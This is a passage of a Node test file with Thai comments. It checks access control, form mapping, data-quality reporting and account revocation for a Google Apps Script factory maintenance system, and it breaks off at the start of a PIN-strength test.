/* ═══ จับคู่ entry.XXXX กับชื่อข้อ ═══
   รอบแรกพิมพ์แต่รหัส พอฟอร์ม UV มีช่องพิมพ์ข้อความ 5 ช่อง เลยไม่มีทางรู้ว่าอันไหนคือผู้ตรวจ
   จับคู่ผิดข้อ = ลิงก์ QR ไปเติมชื่อช่างลงช่องผิด */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Forms.gs", "utf8"), gas);

  const titles = ["\u0e19\u0e49\u0e33\u0e2b\u0e19\u0e31\u0e01\u0e2a\u0e35", "\u0e1c\u0e39\u0e49\u0e15\u0e23\u0e27\u0e08"];
  const url = "https://docs.google.com/forms/d/e/X/viewform?usp=pp_url" +
    "&entry.111=" + gas.formMark_(0) + "&entry.222=" + gas.formMark_(1);
  assert.strictEqual(J(gas.formEntryPairs_(url, titles)),
    J(["\u0e19\u0e49\u0e33\u0e2b\u0e19\u0e31\u0e01\u0e2a\u0e35 = entry.111", "\u0e1c\u0e39\u0e49\u0e15\u0e23\u0e27\u0e08 = entry.222"]));

  // ช่องที่ฟอร์มเติมค่าอื่นมาเอง ต้องไม่ถูกนับเป็นคู่
  assert.strictEqual(J(gas.formEntryPairs_(
    "?entry.999=hello&entry.111=" + gas.formMark_(0), titles)),
    J(["\u0e19\u0e49\u0e33\u0e2b\u0e19\u0e31\u0e01\u0e2a\u0e35 = entry.111"]));

  // ค่าหลอกที่ชี้ไปข้อที่ไม่มีอยู่ ต้องถูกทิ้ง ไม่ใช่กลายเป็น "undefined = entry.333"
  assert.strictEqual(J(gas.formEntryPairs_("?entry.333=zq9zq", titles)), J([]));

  /* ══ ลำดับในการสร้างฟอร์ม ══
     ของเดิมลงทะเบียนทีหลัง setDestination พอ setDestination โยน error
     ฟอร์มที่สร้างไปแล้วไม่ถูกบันทึกไว้ที่ไหน รันซ้ำก็สร้างใบใหม่ทับไปเรื่อย ๆ */
  const src = fs.readFileSync("gas/Forms.gs", "utf8");
  const mk = src.slice(src.indexOf("function makeParamForms"));
  const iReg = mk.indexOf("formRegAdd_(");
  const iDest = mk.indexOf("setDestination(");
  assert.ok(iReg > -1 && iDest > -1);
  assert.ok(iReg < iDest, "\u0e15\u0e49\u0e2d\u0e07\u0e25\u0e07\u0e17\u0e30\u0e40\u0e1a\u0e35\u0e22\u0e19\u0e01\u0e48\u0e2d\u0e19\u0e1c\u0e39\u0e01\u0e44\u0e1f\u0e25\u0e4c\u0e04\u0e33\u0e15\u0e2d\u0e1a \u0e44\u0e21\u0e48\u0e07\u0e31\u0e49\u0e19\u0e44\u0e14\u0e49\u0e1f\u0e2d\u0e23\u0e4c\u0e21\u0e01\u0e33\u0e1e\u0e23\u0e49\u0e32");
  assert.ok(/try \{ form\.setDestination/.test(src),
    "\u0e1c\u0e39\u0e01\u0e44\u0e1f\u0e25\u0e4c\u0e44\u0e21\u0e48\u0e44\u0e14\u0e49 \u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e25\u0e49\u0e21\u0e17\u0e31\u0e49\u0e07\u0e23\u0e2d\u0e1a");
}

/* ═══ สิทธิ์ตามบทบาท ═══
   ไล่ทั้งระบบแล้วเจอสามรู: ADMIN ไม่มีใน RANK · เช็คชีตเปิดให้ดึงโดยไม่ล็อกอิน
   · มี API เปิดใบแจ้งซ่อมที่ไม่ขอ token และไม่มีใครเรียก */
{
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  const app = fs.readFileSync("gas/app.html", "utf8");

  // ── ADMIN ต้องไม่ต่ำกว่าช่าง ──
  const gas = {};
  vm.runInNewContext(code, gas);
  assert.ok(gas.RANK.ADMIN > gas.RANK.TECH,
    "ADMIN \u0e16\u0e39\u0e01\u0e2d\u0e49\u0e32\u0e07\u0e43\u0e19 paramCanApprove_ \u0e08\u0e36\u0e07\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e35\u0e2d\u0e31\u0e19\u0e14\u0e31\u0e1a\u0e43\u0e19 RANK");
  assert.ok(gas.RANK.ADMIN >= gas.RANK.LEAD);
  // ผู้จัดการโรงงาน / รองผู้จัดการโรงงาน / ผู้จัดการแผนก = ระดับเดียวกับ ADMIN ทุกฟังก์ชัน + อนุมัติได้
  for (const r of ["GM", "DGM", "DM"]) {
    assert.strictEqual(gas.RANK[r], gas.RANK.ADMIN, r + " ต้องระดับเดียวกับ ADMIN");
    assert.ok(gas.USER_ROLES.includes(r), r + " ต้องเลือกได้ในหน้าผู้ใช้และสิทธิ์");
    assert.ok(gas.knownRole_(r), r + " ต้องเป็นบทบาทที่ระบบรู้จัก ไม่งั้นล็อกอินแล้วโดนปฏิเสธ");
    assert.strictEqual(gas.pmCanApprove_({ role: r }), true, r + " อนุมัติเลื่อนแผน PM / ล็อกแผนแม่บทได้");
    assert.strictEqual(gas.paramCanApprove_({ role: r }), true, r + " รับรองพารามิเตอร์ได้");
    assert.strictEqual(gas.engLevel_({ role: r, perms: "" }), "manager", r + " เห็นงานวิศวกรระดับผู้จัดการ");
    assert.strictEqual(gas.rdLevel_({ role: r, perms: "" }), "edit", r + " แก้ R&D ได้เหมือน ADMIN");
    assert.strictEqual(gas.isoLevel_({ role: r, perms: "" }), "view", r + " เห็นเมนู ISO");
    assert.strictEqual(gas.isDcc_({ role: r, perms: "DCC" }), false, r + " ไม่ถูกจำกัดแบบบัญชี DCC");
  }
  for (const r of ["TECH", "MT"]) assert.strictEqual(gas.paramCanApprove_({ role: r }), false, r + " รับรองพารามิเตอร์ไม่ได้");
  assert.ok(!/ \|\| m\.role === 'ADMIN'|=== 'ADMIN' \? 'manager'|\['LEAD', 'ENG', 'ADMIN'\]/.test(code), "ห้ามเทียบ 'ADMIN' เป็นสตริงตรง ๆ เพื่อตัดสินสิทธิ์ (บทบาทผู้บริหารจะหลุด)");
  // ฝั่งหน้าเว็บต้องรู้จักบทบาทชุดเดียวกัน ไม่งั้น ADMIN เห็นเมนูไม่ครบ
  const roles = Object.keys(gas.RANK);
  const cut = (mark, n) => app.slice(app.indexOf(mark), app.indexOf(mark) + n);
  const rankLine = cut("const RANK_OF", 200);
  const labelLine = cut("const ROLE_LABEL", 420);
  roles.forEach((r) => {
    assert.ok(rankLine.includes(r + ":"), "RANK_OF ขาด " + r);
    assert.ok(labelLine.includes(r + ":"), "ROLE_LABEL ขาด " + r);
  });

  /* ── ทุกหน้าที่อยู่ใน NEED_LOGIN ต้องมี API ที่ขอ token ──
     หน้าเช็คชีตเคยอยู่หลังล็อกอินแต่ API เปิดโล่ง ใครมีลิงก์ /exec ก็ดึงผลตรวจทั้งโรงงานได้ */
  const head = code.slice(code.indexOf("function apiGetDailyCheck"),
                          code.indexOf("function apiGetDailyCheck") + 320);
  assert.ok(/apiGetDailyCheck\(token/.test(head) && /requireAuth_\(token(, undefined, true)?\)/.test(head),
    "apiGetDailyCheck \u0e15\u0e49\u0e2d\u0e07\u0e02\u0e2d token");
  assert.ok(/gsAuth\("apiGetDailyCheck"/.test(app), "\u0e2b\u0e19\u0e49\u0e32\u0e40\u0e27\u0e47\u0e1a\u0e15\u0e49\u0e2d\u0e07\u0e2a\u0e48\u0e07 token \u0e44\u0e1b\u0e14\u0e49\u0e27\u0e22");

  // ── ทางเขียนที่ไม่ขอ token ต้องเหลือเฉพาะที่ตั้งใจ (ผู้แจ้ง/ฝ่ายผลิตไม่ต้องล็อกอิน) ──
  assert.ok(!/function apiTicketFromCheck/.test(code),
    "API \u0e40\u0e1b\u0e34\u0e14\u0e43\u0e1a\u0e41\u0e08\u0e49\u0e07\u0e0b\u0e48\u0e2d\u0e21\u0e17\u0e35\u0e48\u0e44\u0e21\u0e48\u0e02\u0e2d token \u0e41\u0e25\u0e30\u0e44\u0e21\u0e48\u0e21\u0e35\u0e43\u0e04\u0e23\u0e40\u0e23\u0e35\u0e22\u0e01 \u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35");
}

/* ═══ สวิตช์ "เฉพาะเครื่องที่ฉันดูแล" ═══
   ช่างคนหนึ่งดูแลไม่กี่เครื่อง แต่หน้าจอโชว์ทั้งโรงงาน — เรียงของตัวเองขึ้นก่อนยังต้องไถหา */
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  const idx = fs.readFileSync("gas/index.html", "utf8");
  const css = fs.readFileSync("gas/styles.html", "utf8");
  const code = fs.readFileSync("gas/Code.gs", "utf8");

  ["paramMineOnly", "checkMineOnly", "paramMineWrap", "checkMineWrap"].forEach((id) =>
    assert.ok(idx.includes(`id="${id}"`), "\u0e02\u0e32\u0e14 " + id));
  assert.ok(css.includes(".mine-only"), "\u0e2a\u0e27\u0e34\u0e15\u0e0a\u0e4c\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e35\u0e2a\u0e44\u0e15\u0e25\u0e4c \u0e44\u0e21\u0e48\u0e07\u0e31\u0e49\u0e19\u0e01\u0e14\u0e44\u0e21\u0e48\u0e23\u0e39\u0e49\u0e27\u0e48\u0e32\u0e01\u0e14\u0e44\u0e14\u0e49");
  assert.ok(/mineOnlyBind\("param"/.test(app) && /mineOnlyBind\("check"/.test(app),
    "\u0e15\u0e49\u0e2d\u0e07\u0e43\u0e0a\u0e49\u0e17\u0e31\u0e49\u0e07\u0e2a\u0e2d\u0e07\u0e2b\u0e19\u0e49\u0e32");

  /* ลอจิกของตัวกรอง — ส่วนที่พลาดแล้วหน้าจอว่างเปล่าโดยไม่มี error */
  const ctx = {};
  vm.runInNewContext(
    app.slice(app.indexOf("const mineOnly = {"), app.indexOf("/** ผูกสวิตช์")) +
    "\nvar out = { mineOnly, mineOnlyOn };", ctx,
    { filename: "mineOnly" });

  // หัวหน้าไม่ได้ประจำสถานี -> ต้องเห็นครบทั้งโรงงานเสมอ
  ctx.myStation = () => "";
  ctx.isLead = () => true;
  ctx.out.mineOnly.param = null;
  assert.strictEqual(ctx.out.mineOnlyOn("param"), false, "\u0e2b\u0e31\u0e27\u0e2b\u0e19\u0e49\u0e32\u0e15\u0e49\u0e2d\u0e07\u0e40\u0e2b\u0e47\u0e19\u0e04\u0e23\u0e1a");

  // หัวหน้าที่ "มีสถานี" ด้วยก็ยังต้องเห็นครบ — สถานีไม่ใช่เหตุผลที่จะปิดตาหัวหน้า
  ctx.myStation = () => "EXT";
  ctx.out.mineOnly.param = null;
  assert.strictEqual(ctx.out.mineOnlyOn("param"), false,
    "หัวหน้าที่มีสถานีก็ต้องเห็นครบ");

  // ช่างที่มีสถานี -> เปิดให้เองตั้งแต่แรก
  ctx.myStation = () => "EXT";
  ctx.isLead = () => false;
  ctx.out.mineOnly.check = null;
  assert.strictEqual(ctx.out.mineOnlyOn("check"), true, "\u0e0a\u0e48\u0e32\u0e07\u0e17\u0e35\u0e48\u0e21\u0e35\u0e2a\u0e16\u0e32\u0e19\u0e35 \u0e40\u0e1b\u0e34\u0e14\u0e43\u0e2b\u0e49\u0e40\u0e2d\u0e07");

  // ปิดเองแล้วต้องจำไว้ ไม่ใช่เด้งกลับทุกครั้งที่เปลี่ยนวันที่
  ctx.out.mineOnly.check = false;
  assert.strictEqual(ctx.out.mineOnlyOn("check"), false, "\u0e01\u0e14\u0e1b\u0e34\u0e14\u0e41\u0e25\u0e49\u0e27\u0e15\u0e49\u0e2d\u0e07\u0e08\u0e33");

  // ── ลิงก์ฟอร์มรายเครื่องมาจาก server ──
  assert.ok(/formUrl: \(\(links\[[^\n]*\|\| urls\[/.test(code), "\u0e01\u0e32\u0e23\u0e4c\u0e14\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e35\u0e25\u0e34\u0e07\u0e01\u0e4c\u0e1f\u0e2d\u0e23\u0e4c\u0e21\u0e02\u0e2d\u0e07\u0e15\u0e31\u0e27\u0e40\u0e2d\u0e07");
  assert.ok(app.includes("m.formUrl ?"), "\u0e44\u0e21\u0e48\u0e21\u0e35\u0e25\u0e34\u0e07\u0e01\u0e4c\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e02\u0e36\u0e49\u0e19\u0e1b\u0e38\u0e48\u0e21");
  // ย้ายฟอร์มแล้วลิงก์ต้องไม่ค้างในแคชข้ามวัน
  const cleared = code.match(/removeAll\(\s*\[([^\]]*)\]\)/);
  assert.ok(cleared, "หา clearCache ไม่เจอ");
  ["CACHE_KEY_CONFIG", "CACHE_KEY_HOLIDAY", "CACHE_KEY_CHKFORM", "CACHE_KEY_USERS"]
    .forEach((k) => assert.ok(cleared[1].includes(k), `clearCache ต้องล้าง ${k} ด้วย`));
}

/* ═══ สถานี "ALL" ═══
   หัวหน้าในชีต Users ใช้คำนี้แปลว่าดูแลทั้งโรงงาน ไม่ใช่ชื่อสถานีจริง
   ถ้าอ่านตรงตัวจะได้ 0 เครื่อง แล้วแถบบนหน้าจอโกหกว่าเขาไม่รับผิดชอบอะไรเลย */
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  const ctx = {
    MACHINES: [
      { name: "Extrusion 1 - 80", owner: "EXT" },
      { name: "UV 1", owner: "UV" },
      { name: "Powder mill", owner: "" },
    ],
  };
  vm.runInNewContext(
    app.slice(app.indexOf('const ALL_STATION'), app.indexOf("const isMyMachine")) +
    "\nvar out = { stationMachines };", ctx, { filename: "station" });
  const names = (st) => ctx.out.stationMachines(st).map((m) => m.name);

  assert.strictEqual(J(names("EXT")), J(["Extrusion 1 - 80"]));
  assert.strictEqual(J(names("")), J([]), "\u0e44\u0e21\u0e48\u0e21\u0e35\u0e2a\u0e16\u0e32\u0e19\u0e35 = \u0e44\u0e21\u0e48\u0e21\u0e35\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e02\u0e2d\u0e07\u0e15\u0e31\u0e27\u0e40\u0e2d\u0e07");
  assert.strictEqual(ctx.out.stationMachines("ALL").length, 3, "ALL = \u0e17\u0e31\u0e49\u0e07\u0e42\u0e23\u0e07\u0e07\u0e32\u0e19 \u0e23\u0e27\u0e21\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e17\u0e35\u0e48\u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35\u0e2a\u0e16\u0e32\u0e19\u0e35\u0e14\u0e49\u0e27\u0e22");
  assert.strictEqual(ctx.out.stationMachines(" all ").length, 3, "\u0e2a\u0e30\u0e01\u0e14\u0e15\u0e31\u0e27\u0e40\u0e25\u0e47\u0e01/\u0e21\u0e35\u0e0a\u0e48\u0e2d\u0e07\u0e27\u0e48\u0e32\u0e07\u0e01\u0e47\u0e15\u0e49\u0e2d\u0e07\u0e15\u0e34\u0e14");
  // คืน copy ไม่ใช่ตัวจริง ไม่งั้นใครเผลอ sort ทีเดียวทะเบียนทั้งระบบสลับลำดับ
  ctx.out.stationMachines("ALL").pop();
  assert.strictEqual(ctx.MACHINES.length, 3, "\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e41\u0e01\u0e49\u0e17\u0e30\u0e40\u0e1a\u0e35\u0e22\u0e19\u0e15\u0e31\u0e27\u0e08\u0e23\u0e34\u0e07");
}


/* ═══ dataIssues() — ตัวตรวจคุณภาพข้อมูล ═══
   รายงานที่เงียบไปแม้แค่กองเดียว แย่กว่าไม่มีรายงานเลย
   เพราะคนอ่านแล้วเชื่อว่าข้อนั้นผ่าน — ทุกกองจึงต้องมีเคสที่ปล่อยของเสียเข้าไปจริง */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };

  gas.machines_ = () => [
    { name: "EXT 1", code: "E1", group: "EXT", owner: "\u0e0a\u0e48\u0e32\u0e07 Ext" },
    { name: "Powder mill", code: "PM1", group: "MIX", owner: "" },
    { name: "UV 1", code: "U1", group: "UV", owner: "\u0e0a\u0e48\u0e32\u0e07\u0e22\u0e39\u0e27\u0e35" },
    { name: "uv 1", code: "U1", group: "UV", owner: "\u0e0a\u0e48\u0e32\u0e07 UV" },
  ];
  gas.canonical_ = (n) => String(n || "").trim();

  gas.readSheet_ = () => [
    { "\u0e2d\u0e35\u0e40\u0e21\u0e25": "a@x", "\u0e0a\u0e37\u0e48\u0e2d-\u0e19\u0e32\u0e21\u0e2a\u0e01\u0e38\u0e25": "\u0e2a\u0e21\u0e0a\u0e32\u0e22",
      "\u0e1a\u0e17\u0e1a\u0e32\u0e17": "TECH", "\u0e2a\u0e16\u0e32\u0e19\u0e35\u0e1b\u0e23\u0e30\u0e08\u0e33": "\u0e0a\u0e48\u0e32\u0e07 Ext" },
    { "\u0e2d\u0e35\u0e40\u0e21\u0e25": "b@x", "\u0e0a\u0e37\u0e48\u0e2d-\u0e19\u0e32\u0e21\u0e2a\u0e01\u0e38\u0e25": "\u0e2a\u0e21\u0e2b\u0e0d\u0e34\u0e07",
      "\u0e1a\u0e17\u0e1a\u0e32\u0e17": "SUPER", "\u0e2a\u0e16\u0e32\u0e19\u0e35\u0e1b\u0e23\u0e30\u0e08\u0e33": "ALL" },
    { "\u0e2d\u0e35\u0e40\u0e21\u0e25": "c@x", "\u0e0a\u0e37\u0e48\u0e2d-\u0e19\u0e32\u0e21\u0e2a\u0e01\u0e38\u0e25": "\u0e2a\u0e21\u0e28\u0e23\u0e35",
      "\u0e1a\u0e17\u0e1a\u0e32\u0e17": "ENG", "\u0e2a\u0e16\u0e32\u0e19\u0e35\u0e1b\u0e23\u0e30\u0e08\u0e33": "\u0e0a\u0e48\u0e32\u0e07\u0e44\u0e1f" },
  ];

  gas.paramChecklist_ = () => ({
    "EXT 1": { groups: [{ group: "g", fields: [
      { label: "", key: "", type: "num", std: "", tol: "", unit: "" },
      { label: "\u0e2d\u0e38\u0e13\u0e2b\u0e20\u0e39\u0e21\u0e34", key: "t", type: "num", std: 200, tol: 5, unit: "C" },
      { label: "\u0e2e\u0e35\u0e15\u0e40\u0e15\u0e2d\u0e23\u0e4c", key: "h", type: "num", std: 100, tol: 50, unit: "C" },
    ] }] },
  });

  const sheetOf = (name, vals, by) => ({
    sh: {
      getName: () => name,
      getLastRow: () => vals.length + 1,
      getRange: (r, c, n) => ({ getValues: () => vals.slice(r - 2, r - 2 + n).map((v) => [v]) }),
    },
    head: [], meta: { machine: 0, by },
  });
  gas.checkFormSheets_ = () => [
    sheetOf("Cut-Slot", ["EXT 1", "\u0e1b\u0e01\u0e15\u0e34", "\u0e1b\u0e01\u0e15\u0e34"], 5),
    sheetOf("UV", ["EXT 1"], -1),
  ];

  gas.rowsToObjects_ = () => [
    { ticket_id: "W1", started_at: "2026-10-02T10:00:00", completed_at: "2026-10-02T09:00:00" },
    { ticket_id: "W2", created_at: "2026-10-02T10:00:00", started_at: "2026-10-02T09:00:00" },
    { ticket_id: "W3", status: gas.STATUS_DONE, cause: "", repair_action: "", machine_name: "EXT 1" },
    { ticket_id: "W4", status: gas.STATUS_DONE, cause: "\u0e25\u0e39\u0e01\u0e1b\u0e37\u0e19\u0e41\u0e15\u0e01", repair_action: "\u0e40\u0e1b\u0e25\u0e35\u0e48\u0e22\u0e19" },
  ];

  const PROPS = {
    SHEET_ID: "1abcdefghijklmnopqrstuvwxyz",
    DRIVE_FOLDER_ID: "https://drive.google.com/drive/folders/1Pxv0123456789abcdefghijkl?usp=sharing",
    DASHBOARD_PASSWORD: "abcde",
    AUTH_SECRET: "",
  };
  gas.prop_ = (k) => PROPS[k] || "";

  const r = gas.dataIssues();
  const has = (s) => r.indexOf(s) > -1;

  // ── ทะเบียน ──
  assert.ok(has("Powder mill (MIX)"), "เครื่องไม่มีผู้ดูแลต้องขึ้น");
  assert.ok(!has("EXT 1 (EXT)"), "เครื่องที่มีผู้ดูแลแล้วต้องไม่ขึ้นให้รก");
  assert.ok(has("\u0e0a\u0e37\u0e48\u0e2d\u0e0b\u0e49\u0e33: uv 1"), "ชื่อซ้ำต่างตัวพิมพ์ก็คือซ้ำ");
  assert.ok(has("\u0e23\u0e2b\u0e31\u0e2a\u0e0b\u0e49\u0e33: U1"), "รหัสเครื่องซ้ำ");

  // ── Users ──
  assert.ok(has('\u0e1a\u0e17\u0e1a\u0e32\u0e17 "SUPER"'), "บทบาทนอกระบบต้องขึ้น");
  assert.ok(has('\u0e2a\u0e16\u0e32\u0e19\u0e35 "\u0e0a\u0e48\u0e32\u0e07\u0e44\u0e1f"'), "สถานีของคนที่ไม่มีจริง");
  assert.ok(!has("\u0e2a\u0e21\u0e0a\u0e32\u0e22 \u2014"), "คนที่ข้อมูลครบต้องไม่ขึ้น");
  assert.ok(!has('\u0e2a\u0e16\u0e32\u0e19\u0e35 "ALL"'), "ALL \u0e04\u0e37\u0e2d\u0e04\u0e48\u0e32\u0e17\u0e35\u0e48\u0e16\u0e39\u0e01");

  // ── เช็คลิสต์ ──
  assert.ok(has("EXT 1 \u2014 1 \u0e0a\u0e48\u0e2d\u0e07"), "ช่องไม่มีป้ายต้องนับได้");
  assert.ok(has("\u0e2e\u0e35\u0e15\u0e40\u0e15\u0e2d\u0e23\u0e4c = 100 \u00b150"), "พิกัดกว้างเกินต้องขึ้น");
  assert.ok(!has("\u0e2d\u0e38\u0e13\u0e2b\u0e20\u0e39\u0e21\u0e34 = 200"), "พิกัดปกติต้องไม่ขึ้น");

  // ── เช็คชีต ──
  assert.ok(has('"\u0e1b\u0e01\u0e15\u0e34" \u00d72 \u0e41\u0e16\u0e27'), "แถวขยะต้องนับรวม ไม่ใช่รายงานทีละแถว");
  /* เทียบชื่อชีตเฉยๆ ไม่พอ — "UV" โผล่ในกองอื่นอยู่แล้ว เทสจึงผ่านได้ทั้งที่กองนี้ว่าง */
  assert.ok(/ผู้ตรวจ · ⚠ 1 /.test(r),
    "ชีตที่ไม่มีช่องผู้ตรวจต้องขึ้น 1 ชีต");

  // ── ใบแจ้งซ่อม ──
  assert.ok(has("W1"), "ซ่อมจบก่อนเริ่มซ่อม");
  assert.ok(has("W2"), "เริ่มซ่อมก่อนเวลาแจ้ง");
  assert.ok(has("W3"), "ปิดงานโดยไม่บันทึกสาเหตุ");
  assert.ok(!has("W4"), "ใบที่ครบต้องไม่ขึ้น");

  // ── Script Properties ──
  assert.ok(has("AUTH_SECRET"), "property ที่ขาดต้องขึ้น");
  assert.ok(has("DASHBOARD_PASSWORD \u2014"), "รหัสเดาง่ายต้องขึ้น");
  assert.ok(!has("abcde"), "ห้ามพิมพ์รหัสผ่านออกมาในรายงาน");
  assert.ok(has("DRIVE_FOLDER_ID \u2014 \u0e27\u0e32\u0e07\u0e25\u0e34\u0e07\u0e01\u0e4c"), "ลิงก์แทนรหัสต้องขึ้น (ใช้ได้ แต่อ่านยาก)");
  assert.ok(!has("SHEET_ID \u2014"), "SHEET_ID ที่ถูกต้องไม่ขึ้น");

  /* สามกฎคนละข้อ ต้องมีตัวอย่างของใครของมัน ไม่งั้นลบข้อไหนออกก็ไม่มีเทสพัง */
  const pwFlagged = (v) => {
    PROPS.DASHBOARD_PASSWORD = v;
    return gas.dataIssues().indexOf("DASHBOARD_PASSWORD —") > -1;
  };
  assert.ok(pwFlagged("111111"), "เลขซ้ำล้วน — ยาวพอแต่เดาได้");
  assert.ok(pwFlagged("123456"), "เลขเรียง — ยาวพอและไม่ซ้ำตัว แต่เดาได้");
  assert.ok(!pwFlagged("Brt#2026!mt"), "รหัสที่ใช้ได้ต้องไม่ขึ้น");

  // อ่านอย่างเดียว — ห้ามมีคำสั่งเขียนหลุดเข้ามา
  const src = fs.readFileSync("gas/Code.gs", "utf8");
  const body = src.slice(src.indexOf("function dataIssues()"),
                         src.indexOf("/** \u0e2d\u0e35\u0e40\u0e21\u0e25\u0e02\u0e2d\u0e07\u0e04\u0e19\u0e43\u0e19\u0e17\u0e35\u0e21\u0e15\u0e32\u0e21\u0e0a\u0e37\u0e48\u0e2d */"));
  assert.ok(body.length > 500, "หาตัว dataIssues ไม่เจอ");
  [/setValue/, /appendRow/, /setValues/, /deleteRow/, /\.clear\(/].forEach((re) => {
    assert.ok(!re.test(body), `dataIssues \u0e15\u0e49\u0e2d\u0e07\u0e2d\u0e48\u0e32\u0e19\u0e2d\u0e22\u0e48\u0e32\u0e07\u0e40\u0e14\u0e35\u0e22\u0e27 \u0e41\u0e15\u0e48\u0e40\u0e08\u0e2d: ${re}`);
  });
}


/* ═══ สิทธิ์อ่านสดจากชีต ไม่เชื่อ token อย่างเดียว ═══
   token อายุ 8 ชม. หัวหน้ากดปิดบัญชีตอนบ่ายสอง แล้วคนนั้นยังทำงานถึงเย็น
   ไม่ได้ — การปิดบัญชีต้องมีผลทันที ไม่งั้นการปิดก็ไม่มีความหมาย */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.userFromToken_ = (t) =>
    t === "bad" ? null : { email: "a@x", name: "\u0e0a\u0e48\u0e32\u0e07\u0e0a\u0e25", role: String(t) };

  const USERS = [
    { "\u0e2d\u0e35\u0e40\u0e21\u0e25": "a@x", "\u0e0a\u0e37\u0e48\u0e2d-\u0e19\u0e32\u0e21\u0e2a\u0e01\u0e38\u0e25": "\u0e0a\u0e48\u0e32\u0e07\u0e0a\u0e25",
      "\u0e1a\u0e17\u0e1a\u0e32\u0e17": "TECH", "\u0e43\u0e0a\u0e49\u0e07\u0e32\u0e19": "\u0e43\u0e0a\u0e48", "\u0e2a\u0e16\u0e32\u0e19\u0e35\u0e1b\u0e23\u0e30\u0e08\u0e33": "EXT" },
  ];
  gas.readSheet_ = () => USERS;

  // บทบาทมาจากชีต ไม่ใช่จาก token — token อ้าง LEAD ก็ไม่ช่วย
  assert.strictEqual(gas.requireAuth_("LEAD").role, "TECH",
    "บทบาทต้องมาจากชีต — ไม่งั้นแก้ token เองแล้วเลื่อนขั้นได้");
  assert.strictEqual(gas.requireAuth_("TECH").station, "EXT", "สถานีมาจากชีตด้วย");
  assert.throws(() => gas.requireAuth_("TECH", "LEAD"), /\u0e2a\u0e34\u0e17\u0e18\u0e34/,
    "ช่างทำงานที่ต้องเป็นหัวหน้าไม่ได้");

  // ปิดบัญชีแล้วต้องเข้าไม่ได้ทันที ทั้งที่ token ยังไม่หมดอายุ
  USERS[0]["\u0e43\u0e0a\u0e49\u0e07\u0e32\u0e19"] = "\u0e44\u0e21\u0e48";
  assert.throws(() => gas.requireAuth_("TECH"), /\u0e1b\u0e34\u0e14\u0e43\u0e0a\u0e49\u0e07\u0e32\u0e19/,
    "ปิดบัญชีแล้วต้องใช้งานต่อไม่ได้");
  USERS[0]["\u0e43\u0e0a\u0e49\u0e07\u0e32\u0e19"] = "\u0e43\u0e0a\u0e48";

  // ลบชื่อออกจากชีตไปเลย = ไม่มีสิทธิ์อีกต่อไป
  gas.readSheet_ = () => [];
  assert.throws(() => gas.requireAuth_("TECH"), /\u0e44\u0e21\u0e48\u0e1e\u0e1a\u0e1a\u0e31\u0e0d\u0e0a\u0e35/,
    "คนที่ถูกลบออกจากชีตต้องเข้าไม่ได้");

  /* อ่านชีตไม่ได้ — ไม่ใช่เหตุให้ทั้งโรงงานหยุดทำงาน
     Google ล่มชั่วคราวเกิดขึ้นได้ แต่งานซ่อมรอไม่ได้ */
  gas.readSheet_ = () => { throw new Error("\u0e2d\u0e48\u0e32\u0e19\u0e0a\u0e35\u0e15\u0e44\u0e21\u0e48\u0e44\u0e14\u0e49"); };
  assert.strictEqual(gas.requireAuth_("ENG").role, "ENG",
    "ชีตล่ม — ถอยไปใช้ค่าใน token ดีกว่าปิดระบบทั้งโรงงาน");

  // token ปลอม/หมดอายุ ต้องตกด่านแรกเสมอ
  assert.throws(() => gas.requireAuth_("bad"), /\u0e40\u0e02\u0e49\u0e32\u0e2a\u0e39\u0e48\u0e23\u0e30\u0e1a\u0e1a/);
}

/* ═══ รายชื่อพนักงานไม่หลุดออกกับคนที่ไม่ได้ล็อกอิน ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.verify_ = (t) => t === "good";

  const full = { machines: [{ name: "EXT 1" }], team: [{ name: "\u0e0a\u0e48\u0e32\u0e07\u0e0a\u0e25", role: "TECH" }],
                 companyName: "ACME" };

  const anon = gas.configForViewer_(full, "");
  assert.strictEqual(J(anon.team), J([]), "ไม่มี token = ไม่ได้รายชื่อพนักงาน");
  assert.strictEqual(anon.machines.length, 1, "ทะเบียนเครื่องต้องยังมี — ฝ่ายผลิตแจ้งซ่อมโดยไม่ล็อกอิน");
  assert.strictEqual(anon.companyName, "ACME");
  assert.strictEqual(gas.configForViewer_(full, "good").team.length, 1, "ล็อกอินแล้วเห็นครบ");

  // ตัดสำเนา ไม่ใช่ตัดของจริงในแคช
  assert.strictEqual(full.team.length, 1, "ต้องไม่แก้ก้อนที่อยู่ในแคช");

  // หน้าจอต้องส่ง token ไปด้วย ไม่งั้นก็ไม่มีวันได้รายชื่อ
  const app = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(app.includes('gs("apiGetConfig", getToken())'), "หน้าจอต้องส่ง token ไปกับ apiGetConfig");
  /* ล็อกอินเสร็จต้องโหลด config ซ้ำ — รอบแรกโหลดตอนยังไม่มี token รายชื่อจึงว่าง */
  const after = app.slice(app.indexOf("const res = await login("), app.indexOf("await refresh();", app.indexOf("const res = await login(")));
  assert.ok(after.includes("await loadConfig()"), "หลังล็อกอินต้องโหลด config ใหม่ ไม่งั้นดรอปดาวน์ผู้รับผิดชอบจะว่าง");
}

/* ═══ PIN ของใหม่ต้องยาวพอและไม่เดาง่าย ═══
   บังคับเฉพาะตอนตั้งครั้งแรก — คนที่ใช้ 4 หลักอยู่เดิมยังเข้าได้ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const w = gas.pinTooWeak_;

